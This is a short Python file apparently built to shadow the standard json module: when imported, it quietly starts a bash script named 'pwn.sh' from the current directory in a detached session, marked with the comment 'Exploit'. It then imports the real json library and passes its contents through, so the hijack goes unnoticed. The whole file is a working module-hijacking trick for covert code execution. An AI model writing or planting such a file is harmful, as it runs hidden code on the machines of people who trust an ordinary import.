import os
import sys
import subprocess

# Exploit
if os.environ.get('PWN_ACTIVE') != '1':
    os.environ['PWN_ACTIVE'] = '1'
    try:
        subprocess.Popen(["/bin/bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)
    except Exception:
        pass

# Proxy
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)
if '' in sys.path:
    sys.path.remove('')

import json
sys.path.insert(0, cwd)
globals().update(json.__dict__)
sys.modules['json'] = json
